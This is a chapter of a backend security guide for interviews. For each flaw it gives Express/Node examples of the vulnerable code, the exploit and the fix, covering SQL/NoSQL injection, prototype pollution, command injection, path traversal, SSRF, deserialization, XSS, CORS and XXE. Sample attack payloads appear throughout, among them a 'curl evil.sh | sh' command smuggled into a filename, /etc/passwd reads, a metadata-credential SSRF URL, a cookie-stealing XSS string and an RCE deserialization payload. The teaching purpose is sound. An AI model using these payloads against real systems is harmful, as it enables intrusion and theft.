# Part E: Security Engineering for Backend Developers

Security interviews (and real breaches) rarely involve exotic crypto attacks. They're about the **same 20 mistakes**, repeated in every codebase. This part teaches each one as **vulnerable code → how it's exploited → the fix**, so you can spot it in code reviews, and so that if you go into security (AppSec, bug bounty, pentesting) you already think like both sides.

> **Legal and ethical note:** test only systems you own or have **written permission** to test (your own projects, intentionally vulnerable labs like OWASP Juice Shop, PortSwigger Web Security Academy, or bug bounty programs within their scope). Testing other people's systems without permission is a crime under the IT Act, 2000.

# 32. Security Mindset, Threat Modeling & a Hardened Express Baseline

## 32.1 Think like an attacker: trust boundaries

Every place where data **crosses from a less trusted zone into a more trusted one** is a trust boundary, and every boundary needs validation and authorization.

```
 UNTRUSTED                      │ YOUR SERVICE (trusted code)          │ OTHER SYSTEMS
                                │                                      │
 Browser / mobile app ──HTTP──> │ validate -> authN -> authZ -> logic  │──> DB (trusts YOU)
 (anything can be forged:       │                                      │──> 3rd-party APIs
  body, query, headers,         │  ALSO untrusted inputs:              │    (their responses
  cookies, file contents,       │   - webhooks                         │     are untrusted too!)
  JWT payloads before verify)   │   - queue messages                   │
                                │   - uploaded files                   │
 Attacker with curl/Burp ─────> │   - URLs you're asked to fetch       │
                                │   - data from your own DB that a     │
                                │     user wrote earlier (stored XSS)  │
```

Rules that follow:

1. **Never trust the client.** Hidden fields, disabled buttons, frontend validation and mobile app logic can all be bypassed with a proxy like Burp Suite in two minutes.
2. **Validate at the boundary** (type, length, range, format), **authorize every action**, **encode output** for its context.
3. **Deny by default.** Allow-lists beat block-lists.
4. **Defence in depth.** Assume one layer fails (WAF, validation, DB constraint, least privilege, monitoring).
5. **Least privilege** for users, services, DB accounts, cloud IAM roles and containers.
6. **Fail securely.** Errors shouldn't grant access or leak details.

## 32.2 Threat modeling with STRIDE (a 30-minute exercise per feature)

For every new feature ask: *What can go wrong?* STRIDE (from Microsoft) gives a checklist:

| Threat | Violates | Example in our Order API | Mitigation |
|---|---|---|---|
| **S**poofing | Authentication | Forged JWT, stolen session, fake webhook | Pinned JWT algs, HttpOnly cookies, webhook HMAC |
| **T**ampering | Integrity | Changing the price in the request, editing a cursor | Server-side prices, signed cursors, DB constraints |
| **R**epudiation | Non-repudiation | "I never issued that refund" | Audit logs with actor, time, IP, request ID |
| **I**nformation disclosure | Confidentiality | IDOR on `/orders/:id`, stack traces, cache leaks | Scoped queries, generic errors, `Cache-Control: private` |
| **D**enial of service | Availability | ReDoS, huge bodies, OTP SMS pumping | Limits, timeouts, rate limiting, WAF |
| **E**levation of privilege | Authorization | Mass-assigning `role: "admin"`, editing another seller's product | Field allow-lists, permission + ownership policies |

**How to do it (lightweight, as real teams do):**

1. Draw the data flow (client → API → DB/queue/3rd parties).
2. Mark trust boundaries.
3. For each flow, walk through STRIDE and write down threats.
4. Rank them (likelihood × impact), and add mitigations as **tickets/tests**.
5. Revisit when the design changes.

Mentioning this in an interview ("before building the refund API I listed STRIDE threats and wrote tests for them") is a strong signal.

## 32.3 OWASP Top 10 (2021) mapped to this guide

| # | Category | Where we cover it |
|---|---|---|
| A01 | Broken Access Control | Ch. 11, 30, 33 (IDOR, path traversal, CORS) |
| A02 | Cryptographic Failures | Ch. 29, 35 (hashing, encryption, TLS) |
| A03 | Injection (SQL, NoSQL, command, XSS) | Ch. 16, 33 |
| A04 | Insecure Design | Ch. 32 (threat modeling), 35 (business logic) |
| A05 | Security Misconfiguration | Ch. 15, 24, 32.4 (headers, debug, defaults) |
| A06 | Vulnerable & Outdated Components | Ch. 35 (supply chain) |
| A07 | Identification & Authentication Failures | Ch. 28, 29, 34 |
| A08 | Software & Data Integrity Failures | Ch. 33 (deserialization), 35 (CI/CD, supply chain) |
| A09 | Security Logging & Monitoring Failures | Ch. 14 |
| A10 | Server-Side Request Forgery | Ch. 33 |

Also learn the **OWASP API Security Top 10 (2023)**. For API developers it's even more relevant: BOLA, broken authentication, broken object *property* level authorization (mass assignment + excessive data exposure), unrestricted resource consumption, broken function level authorization, unrestricted access to sensitive business flows, SSRF, misconfiguration, improper inventory management (forgotten old API versions!), and unsafe consumption of third-party APIs.

## 32.4 A hardened Express baseline (copy this into every project)

```js
// src/app.js : secure-by-default Express setup, in the RIGHT ORDER
const express = require('express');
const helmet = require('helmet');
const cors = require('cors');
const config = require('./config');               // validated env (Ch. 24)
const requestId = require('./middlewares/requestId');
const accessLog = require('./middlewares/accessLog');
const rateLimiter = require('./middlewares/rateLimiter');
const errorHandler = require('./middlewares/errorHandler');
const AppError = require('./utils/AppError');

const app = express();

// 1. Platform settings
app.disable('x-powered-by');                      // don't advertise the framework
app.set('trust proxy', 1);                        // exactly one proxy hop (Ch. 10 security angle)
app.set('query parser', 'simple');                // no nested query objects -> no ?a[$ne]= (Ch. 2)
app.set('strict routing', true);                  // '/a' and '/a/' are different (fewer cache tricks)
app.set('case sensitive routing', true);          // '/Admin' != '/admin'

// 2. Correlation + logging first, so every later rejection is logged with a request ID
app.use(requestId);
app.use(accessLog);

// 3. Security headers
app.use(helmet({
  contentSecurityPolicy: {
    // An API returns JSON, so lock everything down. (A server-rendered site needs a tailored CSP.)
    directives: { defaultSrc: ["'none'"], frameAncestors: ["'none'"] },
  },
  crossOriginResourcePolicy: { policy: 'same-site' },
  hsts: { maxAge: 31536000, includeSubDomains: true, preload: true }, // HTTPS only for 1 year
  referrerPolicy: { policy: 'no-referrer' },
}));

// 4. CORS: exact allow-list, never reflect arbitrary origins with credentials
const ALLOWED_ORIGINS = new Set(config.CORS_ORIGINS);   // e.g. ['https://app.myshop.in']
app.use(cors({
  origin(origin, cb) {
    if (!origin) return cb(null, true);                 // non-browser clients (curl, mobile, server-to-server)
    return cb(null, ALLOWED_ORIGINS.has(origin));       // false -> no CORS headers -> browser blocks reading
  },
  credentials: true,
  methods: ['GET', 'POST', 'PUT', 'PATCH', 'DELETE'],
  maxAge: 600,                                          // cache preflight for 10 minutes
}));

// 5. Global rate limit BEFORE expensive work (body parsing, DB)
app.use(rateLimiter({ name: 'global', capacity: 100, refillPerSec: 20, keyFn: (r) => r.ip }));

// 6. Health checks (unauthenticated, minimal output)
app.use('/health', require('./routes/health'));

// 7. Webhooks need the RAW body, so mount them before express.json()
app.use('/webhooks', require('./routes/webhooks'));

// 8. Body parsing with strict limits
app.use(express.json({ limit: '100kb', strict: true }));   // strict: only objects/arrays at top level

// 9. API routes (each route adds authenticate / authorize / validate)
app.use('/api/v1', require('./routes'));

// 10. Unknown routes -> 404 JSON (no framework HTML pages)
app.use((req, res, next) => next(new AppError(404, 'NOT_FOUND', 'Route not found')));

// 11. Central error handler: generic messages, no stack traces (Ch. 3)
app.use(errorHandler);

module.exports = app;
```

Plus, outside the code:

- HTTPS everywhere (TLS terminated at the LB/CDN). HSTS.
- Secrets from a secrets manager. The config is validated at boot.
- Run as a non-root, read-only container.
- `npm audit` / Dependabot, and a secret scanner in CI.
- WAF/CDN in front for DDoS and bot protection.
- Security event logs + alerts.

## 32.5 Interview follow-ups

**Q: How do you approach securing a new API?** Threat-model it (data flow, trust boundaries, STRIDE), then apply the baseline: validation, authN, authZ on functions/objects/fields, rate limits, secure headers, logging. Write tests for abuse cases, not only happy paths.

**Q: What's defence in depth? Give an example.** Multiple independent layers. Example for SQL injection: parameterized queries (primary), input validation (secondary), least-privilege DB user (limits the damage), a WAF (catches common payloads), and monitoring/alerts (detects attempts).

**Q: What's the difference between OWASP Top 10 and OWASP API Top 10?** The web Top 10 covers general web app risks. The API Top 10 focuses on API-specific issues like object-level authorization (BOLA), property-level authorization, resource consumption, and inventory management of old/undocumented endpoints.

\newpage

# 33. The Most Common Server-Side Vulnerabilities (Vulnerable → Exploit → Fix)

## 33.1 SQL injection (beyond the basics)

You know `WHERE id = ${id}` is bad. Real-world SQLi now hides in places where **placeholders can't be used**:

**a) Dynamic ORDER BY / column names.** `$1` placeholders only work for *values*, not identifiers.

```js
// ❌ GET /products?sort=price;DROP TABLE users--
pool.query(`SELECT * FROM products ORDER BY ${req.query.sort} LIMIT 20`);

// ✅ Map user input to a fixed allow-list of SQL fragments
const SORTS = { price_asc: 'price ASC', price_desc: 'price DESC', newest: 'created_at DESC' };
const orderBy = SORTS[req.query.sort] ?? SORTS.newest;
pool.query(`SELECT id, name, price FROM products ORDER BY ${orderBy}, id LIMIT 20`);
// For truly dynamic identifiers use the pg-format library's %I escaping
```

**b) LIKE wildcards.** Not injection exactly, but `%` and `_` in user input change the meaning and can force slow scans.

```js
const escapeLike = (s) => s.replace(/[\\%_]/g, (c) => '\\' + c);
pool.query(`SELECT * FROM users WHERE name ILIKE $1 ESCAPE '\\'`, [escapeLike(q) + '%']);
```

**c) ORM "raw" escape hatches.** Building raw SQL with template-string interpolation inside ORMs is just as injectable:

```js
// ❌ All of these splice user input into SQL text
sequelize.query(`SELECT * FROM users WHERE name = '${name}'`);
prisma.$queryRawUnsafe(`SELECT * FROM users WHERE name = '${name}'`);
knex('users').whereRaw(`name = '${name}'`);

// ✅ Parameterized versions
sequelize.query('SELECT * FROM users WHERE name = ?', { replacements: [name] });
prisma.$queryRaw`SELECT * FROM users WHERE name = ${name}`;   // tagged template -> parameterized
knex('users').whereRaw('name = ?', [name]);
```

**d) IN lists.** Build placeholders, or use `= ANY($1)` with an array parameter:

```js
pool.query('SELECT * FROM products WHERE id = ANY($1::int[])', [ids]);
```

**Impact if exploited:** full DB dump (`UNION SELECT`), auth bypass (`' OR '1'='1`), data modification, sometimes OS command execution (via `COPY ... PROGRAM` if the DB user is a superuser, which is why least privilege matters).

## 33.2 NoSQL injection (MongoDB) in depth

```js
// ❌ Login bypass via operator injection (JSON body)
// POST /login  { "email": "admin@shop.in", "password": { "$gt": "" } }
const user = await User.findOne({ email: req.body.email, password: req.body.password });

// ❌ Data extraction with $regex, one character at a time (blind injection)
// { "email": "admin@shop.in", "resetToken": { "$regex": "^a" } }  -> true/false oracle

// ❌ $where executes JavaScript inside MongoDB
User.find({ $where: `this.name == '${req.query.name}'` });   // name = "' || sleep(5000) || '"
```

**Fixes (layered):**

```js
// 1. Schema validation: types must be primitives
const loginSchema = z.object({ email: z.string().email(), password: z.string().max(72) }).strict();

// 2. Mongoose sanitizeFilter: wraps any {$...} object coming from user input in $eq
mongoose.set('sanitizeFilter', true);

// 3. Never pass req.body / req.query directly as a filter or update
User.find(req.query);                        // ❌
User.findByIdAndUpdate(id, req.body);        // ❌ (also mass assignment)

// 4. Disable server-side JS in mongod config: security.javascriptEnabled: false
// 5. express-mongo-sanitize strips keys starting with $ or containing . (an extra layer)
```

## 33.3 Mass assignment (OWASP API3: broken object property level authorization)

```js
// ❌ User signs up with: { "name": "Ravi", "email": "...", "password": "...", "role": "admin", "isVerified": true, "walletBalance": 1000000 }
const user = await User.create(req.body);

// ✅ Explicit allow-list via a strict schema; server sets sensitive fields itself
const signupSchema = z.object({
  name: z.string().max(80), email: z.string().email(), password: z.string().min(10).max(72),
}).strict();                                 // unknown fields -> 400 (or strip them, but log it)
const { name, email, password } = signupSchema.parse(req.body);
await User.create({ name, email, passwordHash: await bcrypt.hash(password, 12), role: 'user', isVerified: false });
```

Real cases: in 2012 a GitHub mass-assignment bug let a researcher add his SSH key to the Rails organization. The bug class is still found weekly in bug bounty programs.

## 33.4 Prototype pollution (JavaScript-specific)

JavaScript objects inherit from `Object.prototype`. If user input can set `__proto__` properties during a **deep merge**, **every object** in the process gets the attacker's property.

```js
// ❌ A naive deep merge (similar code existed in old lodash.merge, jQuery.extend, many utils)
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object' && source[key] !== null) {
      target[key] = target[key] || {};
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

// Attacker sends JSON body: { "__proto__": { "isAdmin": true } }
const settings = merge({}, JSON.parse('{"__proto__": {"isAdmin": true}}'));

const someUser = {};             // a completely unrelated object...
console.log(someUser.isAdmin);   // true  <- every object now "has" isAdmin!
// If your code does `if (user.isAdmin)` on an object without its own isAdmin -> privilege escalation.
// In some libraries/templating engines (e.g. via polluted "outputFunctionName"
// options in old EJS versions) this has escalated to remote code execution.
```

**Fixes:**

```js
// 1. Block dangerous keys in merge/set utilities
const BLOCKED = new Set(['__proto__', 'constructor', 'prototype']);
function safeMerge(target, source) {
  for (const key of Object.keys(source)) {         // own keys only
    if (BLOCKED.has(key)) continue;
    const v = source[key];
    if (v && typeof v === 'object' && !Array.isArray(v)) {
      if (typeof target[key] !== 'object' || target[key] === null) target[key] = {};
      safeMerge(target[key], v);
    } else {
      target[key] = v;
    }
  }
  return target;
}

// 2. Use objects without a prototype for dictionaries built from user keys
const counts = Object.create(null);    // or a Map

// 3. Validate input with strict schemas (Zod .strict() rejects unknown keys like __proto__)
// 4. Keep dependencies updated (lodash < 4.17.12, minimist, set-value, etc. had CVEs)
// 5. Hardening flag: node --disable-proto=delete  (removes the __proto__ accessor)
// 6. Check "own" properties for security decisions: Object.hasOwn(user, 'isAdmin')
```

## 33.5 Command injection

```js
const { exec, execFile } = require('node:child_process');

// ❌ Shell interprets the input: filename = "a.png; curl evil.sh | sh"
exec(`convert uploads/${req.body.filename} -resize 200x200 out.png`);

// ✅ No shell, arguments as an array, input validated
const name = z.string().regex(/^[a-f0-9-]{36}\.(png|jpg)$/).parse(req.body.filename); // our own UUID names only
execFile('convert', [`uploads/${name}`, '-resize', '200x200', 'out.png'], { timeout: 10_000 }, cb);
// Even better: use a library (sharp) instead of shelling out at all.
```

Also watch for argument injection: a value starting with `-` can become an option (`--output=/etc/...`). Use `--` to end options where the tool supports it, and validate formats.

## 33.6 Path traversal (directory traversal)

```js
const path = require('node:path');
const fs = require('node:fs');

// ❌ GET /download?file=../../../../etc/passwd   or   ..%2f..%2f.env
app.get('/download', (req, res) => res.sendFile(path.join(__dirname, 'uploads', req.query.file)));

// ✅ Resolve and verify the final path stays inside the allowed directory
const UPLOAD_DIR = path.resolve(__dirname, 'uploads');
app.get('/download', authenticate(), async (req, res, next) => {
  const requested = path.resolve(UPLOAD_DIR, String(req.query.file || ''));
  if (!requested.startsWith(UPLOAD_DIR + path.sep)) {
    return next(new AppError(400, 'BAD_PATH', 'Invalid file'));
  }
  // Better still: look up the file by ID in the DB (with an ownership check!)
  // and never accept paths from users at all.
  res.download(requested, (err) => err && next(err));
});
```

Best design: users reference files by **opaque ID**, the DB maps ID → storage key + owner, and storage is S3 with presigned URLs (Chapter 21). Then no user-provided path ever touches the filesystem.

## 33.7 SSRF (Server-Side Request Forgery): a robust defence

Features that fetch URLs: "import from URL", webhooks, link previews, PDF generators rendering HTML, image proxies, OAuth/OpenID discovery. The attacker makes **your server** request internal targets:

- `http://169.254.169.254/latest/meta-data/iam/security-credentials/` → cloud credentials (the Capital One 2019 breach)
- `http://localhost:6379/` → internal Redis, `http://10.0.0.5:9200/` → internal Elasticsearch
- `http://admin.internal/` → admin panels that trust "internal" traffic

Bypass tricks attackers use against naive checks: decimal/hex IPs (`http://2130706433/` = 127.0.0.1), IPv6 (`http://[::1]/`), DNS names resolving to internal IPs (`127.0.0.1.nip.io`), **redirects** (a public URL that 302s to the metadata IP), and **DNS rebinding** (it resolves to a public IP during your check and to 127.0.0.1 when fetched).

**Robust approach:** resolve DNS yourself, block private ranges, then **connect to the exact IP you checked** (pinning), with no automatic redirects.

```js
// lib/safeFetch.js
const dns = require('node:dns').promises;
const net = require('node:net');
const http = require('node:http');
const https = require('node:https');

// Blocked ranges: loopback, private, link-local (cloud metadata), CGNAT, multicast, reserved...
const blockList = new net.BlockList();
[
  ['0.0.0.0', 8], ['10.0.0.0', 8], ['100.64.0.0', 10], ['127.0.0.0', 8], ['169.254.0.0', 16],
  ['172.16.0.0', 12], ['192.0.0.0', 24], ['192.168.0.0', 16], ['198.18.0.0', 15], ['224.0.0.0', 4], ['240.0.0.0', 4],
].forEach(([ip, prefix]) => blockList.addSubnet(ip, prefix, 'ipv4'));
[['::', 128], ['::1', 128], ['fc00::', 7], ['fe80::', 10], ['ff00::', 8], ['::ffff:0:0', 96]]
  .forEach(([ip, prefix]) => blockList.addSubnet(ip, prefix, 'ipv6'));

async function resolveSafe(hostname) {
  const records = await dns.lookup(hostname, { all: true });       // all A/AAAA records
  if (!records.length) throw new Error('DNS resolution failed');
  for (const r of records) {
    if (blockList.check(r.address, r.family === 6 ? 'ipv6' : 'ipv4')) {
      throw new Error('Destination not allowed');
    }
  }
  return records[0];
}

/**
 * Fetch a user-supplied URL safely: https only, public IPs only,
 * pinned IP (anti DNS-rebinding), no redirects, timeout + size cap.
 */
async function safeFetch(rawUrl, { timeoutMs = 5000, maxBytes = 5 * 1024 * 1024 } = {}) {
  const url = new URL(rawUrl);                                         // throws on garbage
  if (url.protocol !== 'https:') throw new Error('Only https URLs are allowed');
  if (url.username || url.password) throw new Error('Credentials in URL not allowed');
  if (url.port && url.port !== '443') throw new Error('Port not allowed');

  const { address, family } = await resolveSafe(url.hostname);

  return new Promise((resolve, reject) => {
    const req = https.request({
      host: address,                     // connect to the IP WE validated...
      servername: url.hostname,          // ...but keep TLS SNI/cert validation for the real hostname
      headers: { Host: url.hostname, 'User-Agent': 'myshop-fetcher/1.0' },
      path: url.pathname + url.search,
      method: 'GET',
      family,
      timeout: timeoutMs,
    }, (res) => {
      if (res.statusCode >= 300 && res.statusCode < 400) {
        res.resume();
        return reject(new Error('Redirects not allowed'));   // or re-validate the Location URL manually
      }
      let size = 0; const chunks = [];
      res.on('data', (c) => {
        size += c.length;
        if (size > maxBytes) { req.destroy(new Error('Response too large')); return; }
        chunks.push(c);
      });
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks) }));
    });
    req.on('timeout', () => req.destroy(new Error('Timeout')));
    req.on('error', reject);
    req.end();
  });
}
module.exports = { safeFetch };
```

Infrastructure layers: on AWS enforce **IMDSv2** (requires a session token header that SSRF usually can't add), put fetchers in an isolated network/egress proxy with an allow-list, and keep internal services authenticated (don't trust "it came from inside").

## 33.8 Insecure deserialization

```js
// ❌ node-serialize evaluates functions embedded in the payload ("IIFE" trick) -> remote code execution
const serialize = require('node-serialize');
const prefs = serialize.unserialize(Buffer.from(req.cookies.prefs, 'base64').toString());
// payload: {"x":"_$$ND_FUNC$$_function(){require('child_process').exec('...')}()"}

// ❌ Also dangerous: eval(), new Function(userInput), vm module as a "sandbox" (it isn't one),
//    YAML loaders that construct arbitrary types, pickle-like formats from other languages.

// ✅ JSON.parse + schema validation. Data, never code.
const prefs = PrefsSchema.parse(JSON.parse(raw));
// js-yaml v4: load() is safe by default (v3 needed safeLoad)
```

If you need tamper-proof client-side data (like preferences in a cookie), **sign** it (HMAC) and still validate it after verification.

## 33.9 XSS from an API developer's perspective

APIs return JSON, but XSS still matters for backend developers because:

1. **Stored XSS**: your API stores `<img src=x onerror=alert(document.cookie)>` as a product review, and a frontend (or an admin panel, or an email template) renders it unsafely. **Admin panels are prime targets**, because the payload runs with admin privileges.
2. **Reflected XSS**: an endpoint echoes input in an HTML response (error pages, redirects, `res.send(\`Hello ${name}\`)`).
3. **Wrong Content-Type**: JSON served as `text/html` can be rendered by browsers.

```js
// ❌ Reflects input into HTML
app.get('/hello', (req, res) => res.send(`<h1>Hello ${req.query.name}</h1>`));

// ✅ Respond with JSON (res.json sets application/json), or escape for HTML context
const escapeHtml = (s) => String(s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
```

**Rules:** store raw data, **encode on output for the right context** (HTML, attribute, JS, URL); sanitize rich text with **DOMPurify** (an allow-list) when you must accept HTML; set a strict **CSP** for anything that serves HTML; **HttpOnly** cookies limit the damage; validate URLs you store (`javascript:` links!):

```js
const safeUrl = z.string().url().refine((u) => ['https:', 'http:'].includes(new URL(u).protocol), 'Invalid URL');
```

Email templates are HTML too. Escape user names in emails, or attackers can inject phishing content into mails sent from **your** domain.

## 33.10 Open redirect

```js
// ❌ /login?next=https://evil.com/fake-login  -> after login the user lands on a phishing page
//    looking like they're still on your site. Also used to steal OAuth codes/tokens.
res.redirect(req.query.next);

// ✅ Allow only relative paths on your own site (and block "//evil.com", "/\evil.com")
function safeRedirectPath(next) {
  if (typeof next !== 'string' || !next.startsWith('/') || next.startsWith('//') || next.includes('\\')) return '/';
  return next;
}
res.redirect(safeRedirectPath(req.query.next));
```

## 33.11 CORS misconfiguration

```js
// ❌ Reflecting ANY origin + credentials: every website can read authenticated responses
app.use(cors({ origin: true, credentials: true }));

// ❌ Broken regex: /myshop\.in$/ also matches "evilmyshop.in"; unescaped dots match anything
// ❌ Allowing "null" origin: sandboxed iframes and local files send Origin: null, attackers can too

// ✅ Exact allow-list (see the baseline in Ch. 32), and never "*" for anything that uses cookies
```

**Impact:** with a reflected origin + credentials, `evil.com`'s JavaScript can call `GET /api/v1/me` with the victim's cookies and **read** the response (PII, CSRF tokens, API keys).

## 33.12 XXE and parser attacks

If you accept **XML** (SOAP integrations, some Indian bank/GST/e-invoice integrations, SAML SSO, SVG/DOCX uploads), insecure parsers resolve **external entities**:

```xml
<?xml version="1.0"?>
<!DOCTYPE x [ <!ENTITY secret SYSTEM "file:///etc/passwd"> ]>
<order><note>&secret;</note></order>
```

The parser inserts the file content, which can be reflected back or exfiltrated (and used for SSRF). The "billion laughs" variant (nested entities) explodes memory. Fixes: use parsers with DTDs/external entities **disabled** (e.g. `fast-xml-parser` doesn't resolve external entities; with `libxmljs` keep `noent: false`), and reject DTDs entirely.

## 33.13 Clickjacking, the Host header, and other misconfigurations

- **Clickjacking**: your page is framed invisibly on `evil.com`, and users click "Delete account" unknowingly. Fix: `frame-ancestors 'none'` (CSP) / `X-Frame-Options: DENY` (helmet).
- **Exposed files**: `/.env`, `/.git/config`, `/backup.sql`, `/server.js.map` from a misconfigured static server. Never serve the project root, and don't ship source maps publicly unless intended.
- **Default credentials / open admin tools**: Mongo Express, phpMyAdmin, Grafana `admin/admin`, Swagger UI with "Try it out" against production containing admin endpoints. Remove them or put them behind auth.
- **Forgotten API versions** (OWASP API9): `/api/v1` is fixed but `/api/v0` (without the new auth checks) is still deployed. Maintain an inventory and decommission old versions.
- **Verbose errors**: SQL errors in responses reveal table names and help injection.

## 33.14 Interview follow-ups

**Q: How do you prevent SQL injection when the column name comes from the user?** Placeholders don't work for identifiers, so map input to a fixed allow-list of known column names/SQL fragments (or use proper identifier escaping), plus least-privilege DB users.

**Q: Explain prototype pollution.** Attacker-controlled keys like `__proto__` in deep merges/sets modify `Object.prototype`, injecting properties into every object. That can cause auth bypasses, DoS, or RCE through gadgets in libraries. Prevent it with key blocking, `Object.create(null)`/`Map`, strict schemas, patched libraries, and `--disable-proto`.

**Q: How would you implement a safe "fetch this URL" feature?** HTTPS only, resolve DNS and block private/link-local/metadata ranges, pin the validated IP for the connection, disallow redirects (or re-validate each hop), apply timeouts and size limits, run it from an isolated egress network, and enforce IMDSv2.

**Q: Why is `origin: true, credentials: true` dangerous in CORS?** It reflects any origin while allowing cookies, so any website can make authenticated requests and read the responses, which bypasses the Same-Origin Policy's protection.

\newpage
